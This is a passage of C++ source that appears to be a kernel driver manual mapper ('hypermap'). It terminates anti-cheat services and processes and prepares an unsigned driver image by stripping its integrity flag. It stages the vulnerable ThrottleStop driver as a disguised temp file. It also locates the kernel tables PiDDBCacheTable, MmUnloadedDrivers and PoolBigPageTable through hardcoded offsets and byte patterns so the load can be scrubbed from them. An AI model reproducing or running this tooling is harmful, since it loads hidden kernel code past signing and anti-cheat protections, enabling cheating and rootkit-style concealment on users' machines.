            s.name = items[i].lpServiceName ? items[i].lpServiceName : L"";
            s.display = items[i].lpDisplayName ? items[i].lpDisplayName : L"";
            s.state = items[i].ServiceStatusProcess.dwCurrentState;
            s.type = items[i].ServiceStatusProcess.dwServiceType;
            out.push_back(s);
        }
        if (resume == 0) break;
    }
    CloseHandle(scm);
    return true;
}

static bool svc_match(const svc_rec& s, const wchar_t** label_out) {
    std::wstring ln = lcw(s.name);
    for (const auto& e : ac_svcs) {
        if (ln == lcw(std::wstring(e.name))) { *label_out = e.label; return true; }
    }
    std::wstring ld = lcw(s.display);
    for (const wchar_t* kw : ac_kw) {
        if (ld.find(kw) != std::wstring::npos) { *label_out = L"keyword"; return true; }
    }
    return false;
}

static const wchar_t* svc_state(DWORD st) {
    switch (st) {
        case SERVICE_STOPPED: return L"STOPPED";
        case SERVICE_START_PENDING: return L"START_PENDING";
        case SERVICE_STOP_PENDING: return L"STOP_PENDING";
        case SERVICE_RUNNING: return L"RUNNING";
        case SERVICE_CONTINUE_PENDING: return L"CONTINUE_PENDING";
        case SERVICE_PAUSE_PENDING: return L"PAUSE_PENDING";
        case SERVICE_PAUSED: return L"PAUSED";
        default: return L"?";
    }
}

static void stop_ac_svcs(std::vector<std::string>& blockers, bool& found_any) {
    found_any = false;
    std::vector<svc_rec> svcs;
    if (!svc_list(svcs)) return;
    LOG("service snapshot: %zu services listed", svcs.size());

    SC_HANDLE scm = OpenSCManagerW(nullptr, nullptr, SC_MANAGER_CONNECT);
    for (const auto& s : svcs) {
        const wchar_t* label = L"";
        if (!svc_match(s, &label)) continue;
        found_any = true;
        LOG("anti-cheat service detected: %ls [%ls] (display=\"%ls\", state=%ls, type=0x%lx)",
            s.name.c_str(), label, s.display.c_str(), svc_state(s.state), (unsigned long)s.type);
        if (s.state == SERVICE_STOPPED) continue;
        if (s.type & SERVICE_KERNEL_DRIVER) {
            LOG("  kernel-mode anti-cheat driver service: NOT auto-stopped (protected; stopping can hang it in STOP_PENDING)");
            continue;
        }
        if (!scm) { ERR("no SCM handle for stopping %ls", s.name.c_str()); continue; }
        SC_HANDLE h = OpenServiceW(scm, s.name.c_str(), SERVICE_STOP | SERVICE_QUERY_STATUS);
        if (!h) {
            ERR("OpenServiceW(%ls, STOP) failed err=%lu", s.name.c_str(), (unsigned long)GetLastError());
            continue;
        }
        SERVICE_STATUS ss{};
        BOOL ok = ControlService(h, SERVICE_CONTROL_STOP, &ss);
        DWORD e = GetLastError();
        if (ok) OK("sent STOP to service %ls (state now %ls)", s.name.c_str(), svc_state(ss.dwCurrentState));
        else ERR("ControlService(STOP) on %ls failed err=%lu", s.name.c_str(), (unsigned long)e);
            bool stopped = false;
        DWORD last_state = ss.dwCurrentState;
        for (int i = 0; i < 40; i++) {
            SERVICE_STATUS_PROCESS ssp{};
            DWORD need = 0;
            if (QueryServiceStatusEx(h, SC_STATUS_PROCESS_INFO, (LPBYTE)&ssp, sizeof(ssp), &need)) {
                last_state = ssp.dwCurrentState;
                if (last_state == SERVICE_STOPPED) { OK("service %ls is STOPPED", s.name.c_str()); stopped = true; break; }
            }
            Sleep(200);
        }
        if (!stopped) WARN("service %ls did not reach STOPPED within 8s (still %ls)", s.name.c_str(), svc_state(last_state));
        CloseServiceHandle(h);
    }
    if (scm) CloseServiceHandle(scm);

    std::vector<svc_rec> after;
    if (svc_list(after)) {
        for (const auto& s : after) {
            const wchar_t* label = L"";
            if (svc_match(s, &label) && s.state != SERVICE_STOPPED) {
                std::string b = "service ";
                b += to_str(s.name);
                b += " [";
                b += to_str(s.display);
                b += "] still ";
                b += to_str(std::wstring(svc_state(s.state)));
                std::string fix;
                if (s.state == SERVICE_STOP_PENDING) {
                    fix = "Service " + to_str(s.name) + " is stuck STOP_PENDING - reboot Windows to clear it (close its game/launcher first), then rerun hypermap";
                } else {
                    fix = "Stop anti-cheat service " + to_str(s.name) + " manually (sc stop " + to_str(s.name) + ") or close its game, then rerun hypermap";
                }
                block(blockers, b, fix);
            }
        }
    }
}

static bool driver_list(std::vector<uint64_t>& bases, std::vector<std::wstring>& names) {
    bases.clear(); names.clear();
    DWORD needed = 0;
    std::vector<LPVOID> addrs(2048);
    if (!EnumDeviceDrivers(addrs.data(), (DWORD)(addrs.size() * sizeof(LPVOID)), &needed)) {
        if (GetLastError() == ERROR_INSUFFICIENT_BUFFER && needed > addrs.size() * sizeof(LPVOID)) {
            addrs.resize(needed / sizeof(LPVOID) + 16);
            if (!EnumDeviceDrivers(addrs.data(), (DWORD)(addrs.size() * sizeof(LPVOID)), &needed)) return false;
        } else return false;
    }
    size_t count = std::min<size_t>(needed / sizeof(LPVOID), addrs.size());
    for (size_t i = 0; i < count; i++) {
        wchar_t nm[MAX_PATH] = {};
        if (!GetDeviceDriverBaseNameW(addrs[i], nm, MAX_PATH)) continue;
        bases.push_back(reinterpret_cast<uint64_t>(addrs[i]));
        names.push_back(nm);
    }
    return true;
}

static void check_ac_drivers(std::vector<std::string>& blockers, bool& found_any) {
    found_any = false;
    std::vector<uint64_t> bases; std::vector<std::wstring> names;
    if (!driver_list(bases, names)) { WARN("EnumDeviceDrivers failed err=%lu", (unsigned long)GetLastError()); return; }
    LOG("kernel module snapshot: %zu loaded drivers", names.size());
    for (size_t i = 0; i < names.size(); i++) {
        std::wstring ln = lcw(names[i]);
        for (const wchar_t* d : ac_drvs) {
            if (ln == lcw(std::wstring(d))) {
                found_any = true;
                LOG("anti-cheat kernel module loaded: %ls @ 0x%llx", names[i].c_str(), (unsigned long long)bases[i]);
                std::string b = "kernel module ";
                b += to_str(names[i]);
                b += " still loaded";
                std::string fix = "Kernel anti-cheat driver " + to_str(names[i]) +
                                  " is still loaded - close its game/launcher and reboot Windows (protected drivers are not auto-stopped), then rerun hypermap";
                block(blockers, b, fix);
                break;
            }
        }
    }
}

static bool ac_precheck(bool force)
{
    std::vector<std::string> blockers;
    bool svc_found = false, drv_found = false;

    LOG("---- anti-cheat / blocker scan ----");
    stop_ac_svcs(blockers, svc_found);
    check_games(blockers);
    kill_ac_procs(blockers);
    check_ac_drivers(blockers, drv_found);

    if (blockers.empty()) {
        if (!svc_found && !drv_found) LOG("no anti-cheat services/drivers/game processes detected");
        else OK("anti-cheat components cleared or not running");
        return true;
    }
    ERR("blockers still present (%zu):", blockers.size());
    for (const auto& b : blockers) ERR("  - %s", b.c_str());
    if (!force) {
        ERR("not mapping while ac/game blockers are up");
        hint("do the steps above then run again. --force skips blockers if you dont care");
        return false;
    }
    WARN("--force set: continuing despite active blockers");
    return true;
}

// target driver pe checks + staging

static bool read_file(const std::wstring& path, std::vector<uint8_t>& out, std::string& err) {
    HANDLE f = CreateFileW(path.c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr, OPEN_EXISTING,
                           FILE_ATTRIBUTE_NORMAL, nullptr);
    if (f == INVALID_HANDLE_VALUE) {
        char b[80];
        _snprintf_s(b, sizeof(b), _TRUNCATE, "CreateFileW failed err=%lu", (unsigned long)GetLastError());
        err = b; return false;
    }
    LARGE_INTEGER sz{};
    if (!GetFileSizeEx(f, &sz) || sz.QuadPart < 0x200 || sz.QuadPart > 64LL * 1024 * 1024) {
        CloseHandle(f); err = "bad file size (expected 0x200..64MB)"; return false;
    }
    out.resize((size_t)sz.QuadPart);
    DWORD rd = 0;
    BOOL ok = ReadFile(f, out.data(), (DWORD)out.size(), &rd, nullptr);
    CloseHandle(f);
    if (!ok || rd != out.size()) { err = "ReadFile failed or short read"; return false; }
    return true;
}

struct pe_image {
    IMAGE_DOS_HEADER* dos = nullptr;
    IMAGE_NT_HEADERS64* nt = nullptr;
    PIMAGE_SECTION_HEADER secs = nullptr;
    uint32_t image_size = 0, headers_size = 0, entry_rva = 0;
};

static bool parse_driver(std::vector<uint8_t>& raw, pe_image& pd, std::string& err)
{
    auto fail = [&](const char* m) { err = m; return false; };
    if (raw.size() < sizeof(IMAGE_DOS_HEADER) + sizeof(IMAGE_NT_HEADERS64)) return fail("file too small");
    auto* dos = reinterpret_cast<IMAGE_DOS_HEADER*>(raw.data());
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) return fail("missing MZ");
    if (dos->e_lfanew < 0 || (uint64_t)dos->e_lfanew + sizeof(IMAGE_NT_HEADERS64) > raw.size())
        return fail("bad e_lfanew");
    auto* nt = reinterpret_cast<IMAGE_NT_HEADERS64*>(raw.data() + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) return fail("missing PE signature");
    if (nt->FileHeader.Machine != IMAGE_FILE_MACHINE_AMD64) return fail("not x64");
    if (nt->OptionalHeader.Magic != IMAGE_NT_OPTIONAL_HDR64_MAGIC) return fail("not PE32+");
    if (nt->FileHeader.NumberOfSections == 0 || nt->FileHeader.NumberOfSections > 96) return fail("bad section count");
    if (nt->FileHeader.SizeOfOptionalHeader < 0xF0) return fail("optional header too small");
    uint32_t img_sz = nt->OptionalHeader.SizeOfImage;
    if (img_sz < 0x2000 || img_sz > 0x20000000) return fail("SizeOfImage out of range");
    uint32_t hdr_sz = nt->OptionalHeader.SizeOfHeaders;
    if (hdr_sz > raw.size() || hdr_sz > img_sz) return fail("SizeOfHeaders invalid");
    if (!nt->OptionalHeader.AddressOfEntryPoint || nt->OptionalHeader.AddressOfEntryPoint >= img_sz)
        return fail("AddressOfEntryPoint invalid");
    uint64_t sec_table = (uint64_t)dos->e_lfanew + sizeof(IMAGE_NT_HEADERS64);
    if (sec_table + (uint64_t)nt->FileHeader.NumberOfSections * sizeof(IMAGE_SECTION_HEADER) > raw.size())
        return fail("section table out of file");
    auto* secs = reinterpret_cast<PIMAGE_SECTION_HEADER>(raw.data() + sec_table);
    for (WORD i = 0; i < nt->FileHeader.NumberOfSections; i++) {
        const auto& s = secs[i];
        if (s.SizeOfRawData &&
            (!s.PointerToRawData || (uint64_t)s.PointerToRawData + s.SizeOfRawData > raw.size()))
            return fail("section raw range out of file");
        if (s.Misc.VirtualSize && (uint64_t)s.VirtualAddress + s.Misc.VirtualSize > img_sz) return fail("section virtual range out of image");
        if (s.SizeOfRawData && (uint64_t)s.VirtualAddress + s.SizeOfRawData > img_sz) return fail("section raw range out of image");
    }
    {
        uint32_t entry = nt->OptionalHeader.AddressOfEntryPoint;
        bool entry_exec = false;
        for (WORD i = 0; i < nt->FileHeader.NumberOfSections; i++) {
            const auto& s = secs[i];
            uint32_t span = std::max(s.Misc.VirtualSize, s.SizeOfRawData);
            if ((s.Characteristics & IMAGE_SCN_MEM_EXECUTE) &&
                entry >= s.VirtualAddress && entry < s.VirtualAddress + span) {
                entry_exec = true;
                break;
            }
        }
        if (!entry_exec) return fail("AddressOfEntryPoint not inside an executable section");
    }
    pd.dos = dos; pd.nt = nt; pd.secs = secs;
    pd.image_size = img_sz; pd.headers_size = hdr_sz; pd.entry_rva = nt->OptionalHeader.AddressOfEntryPoint;
    return true;
}

static bool check_reloc(const std::vector<uint8_t>& img, const pe_image& pd, uint32_t* count_out, std::string& err)
{
    *count_out = 0;
    const auto& dir = pd.nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC];
    if (!dir.VirtualAddress || !dir.Size) return true; // no reloc dir, position independent image
    if ((uint64_t)dir.VirtualAddress + dir.Size > pd.image_size) { err = "reloc directory out of image"; return false; }
    uint32_t consumed = 0;
    const uint8_t* base = img.data() + dir.VirtualAddress;
    while (consumed + sizeof(IMAGE_BASE_RELOCATION) <= dir.Size) {
        const auto* blk = reinterpret_cast<const IMAGE_BASE_RELOCATION*>(base + consumed);
        if (blk->SizeOfBlock < sizeof(IMAGE_BASE_RELOCATION) || (blk->SizeOfBlock & 1) ||
            blk->SizeOfBlock > dir.Size - consumed) { err = "bad reloc block"; return false; }
        uint32_t n = (blk->SizeOfBlock - sizeof(IMAGE_BASE_RELOCATION)) / 2;
        const uint16_t* ents = reinterpret_cast<const uint16_t*>(blk + 1);
        for (uint32_t i = 0; i < n; i++) {
            uint16_t t = ents[i] >> 12, off = ents[i] & 0xFFF;
            if (t == IMAGE_REL_BASED_ABSOLUTE) continue;
            if (t != IMAGE_REL_BASED_DIR64) {
                char b[64]; _snprintf_s(b, sizeof(b), _TRUNCATE, "unsupported reloc type %u", t); err = b; return false;
            }
            if ((uint64_t)blk->VirtualAddress + off + 8 > pd.image_size) { err = "reloc target out of image"; return false; }
            (*count_out)++;
        }
        consumed += blk->SizeOfBlock;
    }
    return true;
}

static void show_imports(const std::vector<uint8_t>& img, const pe_image& pd) {
    const auto& dir = pd.nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT];
    if (!dir.VirtualAddress || !dir.Size) { LOG("imports: none"); return; }
    if ((uint64_t)dir.VirtualAddress + dir.Size > pd.image_size) { WARN("import directory out of image"); return; }
    const uint8_t* base = img.data() + dir.VirtualAddress;
    for (size_t d = 0; d + sizeof(IMAGE_IMPORT_DESCRIPTOR) <= dir.Size; d += sizeof(IMAGE_IMPORT_DESCRIPTOR)) {
        const auto* desc = reinterpret_cast<const IMAGE_IMPORT_DESCRIPTOR*>(base + d);
        if(!desc->Name && !desc->FirstThunk) break;
        if (!desc->Name || desc->Name >= pd.image_size) { WARN("malformed import descriptor %zu", d); break; }
        const char* mod = reinterpret_cast<const char*>(img.data() + desc->Name);
        char modbuf[33] = {};
        for (size_t k = 0; k < 32 && (size_t)desc->Name + k < pd.image_size && mod[k]; k++) modbuf[k] = mod[k];
        uint32_t lookup_rva = desc->OriginalFirstThunk ? desc->OriginalFirstThunk : desc->FirstThunk;
        uint32_t n = 0;
        if (lookup_rva && (uint64_t)lookup_rva + 8 <= pd.image_size) {
            const auto* th = reinterpret_cast<const IMAGE_THUNK_DATA64*>(img.data() + lookup_rva);
            while (n < 4096 && (uint64_t)lookup_rva + (uint64_t)(n + 1) * 8 <= pd.image_size && th[n].u1.AddressOfData) n++;
        }
        LOG("imports: %-24s %u functions%s", modbuf, n,
            (desc->OriginalFirstThunk ? "" : " (no OFT)"));
    }
}

static void fix_cookie(std::vector<uint8_t>& img, const pe_image& pd) {
    const auto& dir = pd.nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_LOAD_CONFIG];
    if (!dir.VirtualAddress || dir.Size < 0x60) return;
    if ((uint64_t)dir.VirtualAddress + 0x60 > pd.image_size) return;
    uint64_t cookie_va = 0;
    memcpy(&cookie_va, img.data() + dir.VirtualAddress + 0x58, 8);
    if (!cookie_va) return;
    uint64_t pref = pd.nt->OptionalHeader.ImageBase;
    if (cookie_va < pref) return;
    uint64_t rva = cookie_va - pref;
    if (rva + 8 > pd.image_size) return;
    uint64_t cur = 0;
    memcpy(&cur, img.data() + rva, 8);
    LOG("LoadConfig SecurityCookie @ rva 0x%llx current=0x%llx", (unsigned long long)rva, (unsigned long long)cur);
    if (cur == 0x2B992DDFA232ULL) {
        uint64_t nc = 0x2B992DDFA232ULL ^ (uint64_t)GetCurrentProcessId() ^ (uint64_t)GetCurrentThreadId();
        if (nc == 0x2B992DDFA232ULL) nc++;
        memcpy(img.data() + rva, &nc, 8);
        OK("stack cookie fixed -> 0x%llx", (unsigned long long)nc);
    }
}

static bool build_image(const std::wstring& path, std::vector<uint8_t>& raw,
                              std::vector<uint8_t>& staged, pe_image& pd, std::string& err) {
    if (!read_file(path, raw, err)) return false;
    if (!parse_driver(raw, pd, err)) return false;

    LOG("driver: %s", to_str(path).c_str());
    LOG("  file size = 0x%zx, TimeDateStamp = 0x%08X, Subsystem = %u, Characteristics = 0x%04X",
        raw.size(), pd.nt->FileHeader.TimeDateStamp, pd.nt->OptionalHeader.Subsystem,
        pd.nt->FileHeader.Characteristics);
    LOG("  ImageBase = 0x%llx, SizeOfImage = 0x%x, SizeOfHeaders = 0x%x, EntryRVA = 0x%x",
        (unsigned long long)pd.nt->OptionalHeader.ImageBase, pd.image_size,
        pd.headers_size, pd.entry_rva);
    LOG("  DllCharacteristics = 0x%04X, NumberOfSections = %u",
        pd.nt->OptionalHeader.DllCharacteristics, pd.nt->FileHeader.NumberOfSections);
    if (pd.nt->OptionalHeader.Subsystem != IMAGE_SUBSYSTEM_NATIVE)
        WARN("Subsystem is %u (expected NATIVE=1 for a kernel driver)", pd.nt->OptionalHeader.Subsystem);
    for (WORD i = 0; i < pd.nt->FileHeader.NumberOfSections; i++) {
        const auto& s = pd.secs[i];
        char nm[9] = {}; memcpy(nm, s.Name, 8);
        DBG("  section %-8s VA=0x%08x VSize=0x%x Raw=0x%x RawPtr=0x%x Chars=0x%08x",
            nm, s.VirtualAddress, s.Misc.VirtualSize, s.SizeOfRawData, s.PointerToRawData, s.Characteristics);
    }

        staged.assign(pd.image_size, 0);
    memcpy(staged.data(), raw.data(), pd.headers_size);
    for (WORD i = 0; i < pd.nt->FileHeader.NumberOfSections; i++) {
        const auto& s = pd.secs[i];
        if (!s.SizeOfRawData) continue;
        uint32_t copy = std::min<uint32_t>(s.SizeOfRawData, s.Misc.VirtualSize ? s.Misc.VirtualSize : s.SizeOfRawData);
        if ((uint64_t)s.VirtualAddress + copy > staged.size()) { err = "section copy overflow"; return false; }
        memcpy(staged.data() + s.VirtualAddress, raw.data() + s.PointerToRawData, copy);
    }

    pe_image sp = pd;
    sp.dos = reinterpret_cast<IMAGE_DOS_HEADER*>(staged.data());
    sp.nt = reinterpret_cast<IMAGE_NT_HEADERS64*>(staged.data() + sp.dos->e_lfanew);
    sp.secs = reinterpret_cast<PIMAGE_SECTION_HEADER>(staged.data() + sp.dos->e_lfanew + sizeof(IMAGE_NT_HEADERS64));

    uint32_t reloc_count = 0;
    if (!check_reloc(staged, sp, &reloc_count, err)) return false;
    LOG("relocations: %u DIR64 entries%s", reloc_count, reloc_count ? "" : " (image is RIP-relative)");

    sp.nt->OptionalHeader.DllCharacteristics &= ~IMAGE_DLLCHARACTERISTICS_FORCE_INTEGRITY;
    fix_cookie(staged, sp);
    show_imports(staged, sp);

    pd = sp;
    return true;
}

// throttlestop setup, temp sys + service gets pulled after

static const wchar_t* VULN_NAME = L"ThrottleStop";
static const wchar_t* DROP_FILE = L"C:\\Windows\\Temp\\pwrmon.sys";

// per-nt-build globals. all are checked by timestamp before any of them get
// touched - wrong piddb lock RVA = ExAcquireResourceExclusiveLite on random data
// = bugcheck 0x18. add new builds here, everything else maps without scrubbing.
// verified nt builds (add more rows from PDB symbols whenever a new update ships;
// every row is checked by nt TimeDateStamp before use). anything not in the
// table falls back to the pattern scanners below.
struct nt_build {
    uint32_t ts;
    const char* ver;
    uint64_t piddb_lock;
    uint64_t piddb_table;
    uint64_t unloaded;
    uint64_t poolbig_table;
    uint64_t poolbig_size;
    uint64_t poolbig_stride; // 0x18 on win10, 0x20 on win11 (ProcessBilled field)
    uint64_t ksdt;           // KeServiceDescriptorTable RVA
};

static const nt_build kBuilds[] = {
    { 0x1C62BEE3u, "19041.6456", 0xC44B40, 0xD2F000, 0xC2A440, 0xC16B70, 0xC16B88, 0x18, 0xE018C0ULL },
    { 0xEAEB45C9u, "19041.3324", 0xC44A80, 0xD2F000, 0xC2A7F8, 0xC169E8, 0xC169E0, 0x18, 0xE018C0ULL },
    { 0x39584DE7u, "19041.7940", 0xC44B60, 0xD2F000, 0xC2A8A8, 0xC19330, 0xC19348, 0x18, 0xE018C0ULL },
    { 0x58BAD9EEu, "22000.3260", 0xC45F40, 0xD3D330, 0xC29CA8, 0xC157B8, 0xC157C0, 0x20, 0xE018C0ULL },
    { 0x45D9E6CEu, "22621.7714", 0xC5CA20, 0xD55320, 0xC13618, 0xC2D790, 0xC2D7A8, 0x20, 0xE018C0ULL },
    { 0x30118B44u, "26100.10248", 0xF8C800, 0xFDB490, 0xEF57D0, 0xEFB088, 0xEFB068, 0x20, 0x12018C0ULL },
    { 0xF9310087u, "28000.3779", 0xF85480, 0xFD94C0, 0xEFA0E8, 0xF03908, 0xF038F0, 0x20, 0x12018C0ULL },
    { 0xE78894BCu, "17763.9623", 0x435CA0, 0x96FEB0, 0x41BB18, 0x408238, 0x40AA68, 0x18, 0x55A880ULL },
};

static const nt_build* find_build(uint32_t ts) {
    for (const auto& b : kBuilds)
        if (b.ts == ts) return &b;
    return nullptr;
}

// ---------------------------------------------------------------------------
// dynamic nt symbol/global resolution for builds not in kBuilds
// ---------------------------------------------------------------------------

struct nt_resolved {
    bool have_piddb = false;
    uint64_t piddb_lock_rva = 0, piddb_table_rva = 0;
    bool have_unloaded = false;
    uint64_t unloaded_rva = 0;
    bool have_poolbig = false;
    uint64_t poolbig_table_rva = 0, poolbig_size_rva = 0, poolbig_stride = 0x18;
    std::vector<uint32_t> ksdt_rvas;
    std::vector<std::pair<uint32_t, uint32_t>> poolbig_pairs;
};

// pat entries: 0..255 exact byte, -1 wildcard
static std::vector<uint32_t> pattern_hits(const pefile& pe, const std::vector<int>& pat, size_t max_hits) {
    std::vector<uint32_t> hits;
    std::vector<pefile::sec_info> secs = pe.section_list();
    const size_t n = pat.size();
    for (const auto& s : secs) {
        if (!(s.chars & 0x20000000)) continue;
        const uint8_t* d = pe.data + s.rp;
        for (size_t i = 0; i + n <= s.rsz; i++) {
            bool ok = true;
            for (size_t j = 0; j < n; j++) {
                if (pat[j] >= 0 && d[i + j] != (uint8_t)pat[j]) { ok = false; break; }
            }
            if (ok) {
                hits.push_back(s.va + (uint32_t)i);
                if (hits.size() >= max_hits) return hits;
            }
        }
    }
    return hits;
}

static bool resolve_lea_rip(const pefile& pe, uint32_t instr_rva, uint32_t* target_out) {
    uint8_t b[7] = {};
    if (!pe.rva_read(instr_rva, b, sizeof(b))) return false;
    if (b[0] != 0x48 || b[1] != 0x8D) return false; // caller picked modrm 0x0D etc; only check rex/opcode
    int32_t disp = *(int32_t*)(b + 3);
    int64_t t = (int64_t)instr_rva + 7 + disp;
    if (t < 0 || t > 0xFFFFFFFFLL) return false;
    *target_out = (uint32_t)t;
    return true;
}

// true if [rva, rva+n) lies inside a non-executable image section (globals live
// in .data, ALMOSTRO, PAGEDATA, ... depending on the build)
static bool rva_in_nonexec_section(const pefile& pe, uint32_t rva, uint32_t n) {
    for (int i = 0; i < pe.num_sections(); i++) {
        uint8_t* s = pe.sections() + i * 40;
        uint32_t vsz = *(uint32_t*)(s + 8), va = *(uint32_t*)(s + 12);
        uint32_t rsz = *(uint32_t*)(s + 16), ch = *(uint32_t*)(s + 36);
        uint32_t span = std::max(vsz, rsz);
        if (rva >= va && (uint64_t)rva + n <= (uint64_t)va + span)
            return !(ch & 0x20000000);
    }
    return false;
}

// try to find PiDDBLock near a PiDDBCacheTable reference match: the lock is
// referenced by a repeated `lea rcx,[rip+x]` (x non-exec, x != table) in the
// same pageable function shortly before the table reference.
static bool find_lock_near(const pefile& pe, const std::vector<pefile::sec_info>& secs,
                           uint32_t m0, uint32_t table, uint32_t* lock_out) {
    const uint32_t W = 0x1000;
    for (const auto& s : secs) {
        if (!(s.chars & 0x20000000)) continue;
        if (m0 < s.va || m0 >= s.va + s.rsz) continue;
        const uint8_t* d = pe.data + s.rp;
        uint32_t lo = (m0 - s.va > W) ? (m0 - W) : s.va;
        uint32_t hi = m0;
        struct cand { uint32_t tgt; int count; uint32_t lastpos; };
        std::vector<cand> cands;
        for (uint32_t r = lo; r + 7 <= hi; r++) {
            size_t o = (size_t)(r - s.va);
            if (d[o] != 0x48 || d[o + 1] != 0x8D || d[o + 2] != 0x0D) continue;
            int32_t disp = *(const int32_t*)(d + o + 3);
            int64_t t = (int64_t)r + 7 + disp;
            if (t < 0 || t > 0xFFFFFFFFLL) continue;
            uint32_t tgt = (uint32_t)t;
            if (tgt == table || !rva_in_nonexec_section(pe, tgt, 0x68)) continue;
            bool found = false;
            for (auto& c : cands) if (c.tgt == tgt) { c.count++; c.lastpos = r; found = true; break; }
            if (!found) cands.push_back({ tgt, 1, r });
        }
        int best_count = 0;
        uint32_t best_pos = 0, best_lock = 0;
        for (auto& c : cands) {
            if (c.count >= 2 && (best_count == 0 || c.lastpos > best_pos)) {
                best_count = c.count; best_pos = c.lastpos; best_lock = c.tgt;
            }
        }
        if (best_count >= 2) { *lock_out = best_lock; return true; }
        return false;
    }
    return false;
}

// PiDDBCacheTable via lea pattern; PiDDBLock via the repeated `lea rcx,[lock]`
// pair right before the table reference in the same pageable function
// (validated against 17763/19041/22000/22621/26100/28000 nt builds).
static bool scan_piddb(const pefile& pe,
                       uint32_t* table_out, uint32_t* lock_out, std::string& how) {
    std::vector<pefile::sec_info> secs = pe.section_list();
    struct tmatch { uint32_t match, lea_rva, table; };
    std::vector<tmatch> tms;
    const std::vector<int> t1 = {0x66, 0x03, 0xD2, 0x48, 0x8D, 0x0D, -1, -1, -1, -1};
    const std::vector<int> t2 = {0x48, 0x8B, 0xF9, 0x33, 0xC0, 0x48, 0x8D, 0x0D, -1, -1, -1, -1};
    for (uint32_t m : pattern_hits(pe, t1, 8)) tms.push_back({ m, m + 3, 0 });
    for (uint32_t m : pattern_hits(pe, t2, 8)) tms.push_back({ m, m + 5, 0 });
    struct tcand { uint32_t table; int votes; };
    std::vector<tcand> votes;
    for (auto& tm : tms) {
        uint32_t tgt = 0;
        if (!resolve_lea_rip(pe, tm.lea_rva, &tgt)) continue;
        if (!rva_in_nonexec_section(pe, tgt, 0x68)) continue;
        tm.table = tgt;
        bool found = false;
        for (auto& v : votes) if (v.table == tgt) { v.votes++; found = true; break; }
        if (!found) votes.push_back({ tgt, 1 });
    }
    // pattern hits can have false positives that resolve to unrelated globals
    // (e.g. 28000 has a second t2 site in .text). a candidate only counts when a
    // valid PiDDBLock reference sits right before its match.
    for (auto& v : votes) {
        for (auto& tm : tms) {
            if (tm.table != v.table) continue;
            uint32_t lock = 0;
            if (find_lock_near(pe, secs, tm.match, v.table, &lock)) {
                *table_out = v.table;
                *lock_out = lock;
                how = "patterns + proximity";
                return true;
            }
        }
    }
    if (votes.empty()) return false;

    // fallback: kdmapper-style PiDDBLock patterns (cover 22000/22621 and some updates)
    const std::vector<int> p1 = {
        0x8B,0xD8,0x85,0xC0,0x0F,0x88,-1,-1,-1,-1,0x65,0x48,0x8B,0x04,0x25,-1,-1,-1,-1,
        0x66,0xFF,0x88,-1,-1,-1,-1,0xB2,0x01,0x48,0x8D,0x0D,-1,-1,-1,-1,
        0xE8,-1,-1,-1,-1,0x4C,0x8B,0x00,0x24 };
    const std::vector<int> p2 = {
        0x48,0x8B,0x0D,-1,-1,-1,-1,0x48,0x85,0xC9,0x0F,0x85,-1,-1,-1,-1,
        0x48,0x8D,0x0D,-1,-1,-1,-1,0xE8,-1,-1,-1,-1,0xE8 };
    const std::vector<int> p3 = {
        0x8B,0xD8,0x85,0xC0,0x0F,0x88,-1,-1,-1,-1,0x65,0x48,0x8B,0x04,0x25,-1,-1,-1,-1,
        0x48,0x8D,0x0D,-1,-1,-1,-1,0xB2,0x01,0x66,0xFF,0x88,-1,-1,-1,-1,0x90,
        0xE8,-1,-1,-1,-1,0x4C,0x8B,0x00,0x24 };
    struct lp { const std::vector<int>* pat; uint32_t lea_off; };
    std::vector<lp> lps = { { &p1, 28 }, { &p2, 16 }, { &p3, 19 } };
    for (auto& x : lps) {
        for (uint32_t m : pattern_hits(pe, *x.pat, 4)) {
            uint32_t tgt = 0;
            if (!resolve_lea_rip(pe, m + x.lea_off, &tgt)) continue;
            if (!rva_in_nonexec_section(pe, tgt, 0x68)) continue;
            *table_out = votes[0].table;
            *lock_out = tgt;
            how = "kdmapper patterns";
            return true;
        }
    }
    return false;
}

// PoolBigPageTable / PoolBigPageTableSize: code doing the big-pool hash lookup
// has `imul reg, reg, 0x9e5f` right after loading both globals via RIP-relative
// movs. collect every non-exec target referenced within 0x90 bytes before each
// imul site as candidate pairs; runtime values pick the real pair.
static void scan_poolbig_pairs(const pefile& pe,
                               std::vector<std::pair<uint32_t, uint32_t>>& pairs) {
    std::vector<pefile::sec_info> secs = pe.section_list();
    auto add_pair = [&](uint32_t a, uint32_t b) {
        if (a == b) return;
        if (pairs.size() >= 32) return;
        if (a > b) std::swap(a, b);
        for (const auto& p : pairs) if (p.first == a && p.second == b) return;
        pairs.push_back({ a, b });
    };
    for (const auto& s : secs) {
        if (!(s.chars & 0x20000000)) continue;
        const uint8_t* d = pe.data + s.rp;
        for (size_t k = 4; k + 4 <= s.rsz; k++) {
            if (d[k] != 0x5F || d[k + 1] != 0x9E || d[k + 2] != 0x00 || d[k + 3] != 0x00) continue;
            bool is_rex = (d[k - 3] == 0x48 || d[k - 3] == 0x49 || d[k - 3] == 0x4C || d[k - 3] == 0x4D);
            bool enc = (is_rex && d[k - 2] == 0x69) || (d[k - 2] == 0x69);
            if (!enc) continue;
            uint32_t refs[8];
            int nrefs = 0;
            size_t lo = (k > 0x90) ? (k - 0x90) : 0;
            size_t hi = k;
            for (size_t j = lo; j + 7 <= hi; j++) {
                if (!(d[j] == 0x48 || d[j] == 0x4C)) continue;
                if (d[j + 1] != 0x8B || (d[j + 2] & 0xC7) != 0x05) continue;
                int32_t disp = *(const int32_t*)(d + j + 3);
                int64_t t = (int64_t)s.va + (int64_t)j + 7 + disp;
                if (t < 0 || t > 0xFFFFFFFFLL) continue;
                uint32_t tgt = (uint32_t)t;
                if (!rva_in_nonexec_section(pe, tgt, 8)) continue;
                bool dup = false;
                for (int q = 0; q < nrefs; q++) if (refs[q] == tgt) { dup = true; break; }
                if (!dup && nrefs < 8) refs[nrefs++] = tgt;
            }
            for (int a = 0; a < nrefs; a++)
                for (int b = a + 1; b < nrefs; b++)
                    add_pair(refs[a], refs[b]);
        }
    }
}

static void resolve_nt_static(const pefile& ntpe, const nt_build* nb, uint32_t os_build, nt_resolved& r) {
    static const uint32_t kKsdtGeneric[] = { 0xE018C0, 0x12018C0, 0x55A880 };
    auto add_ksdt = [&](uint32_t v) {
        if (!v) return;
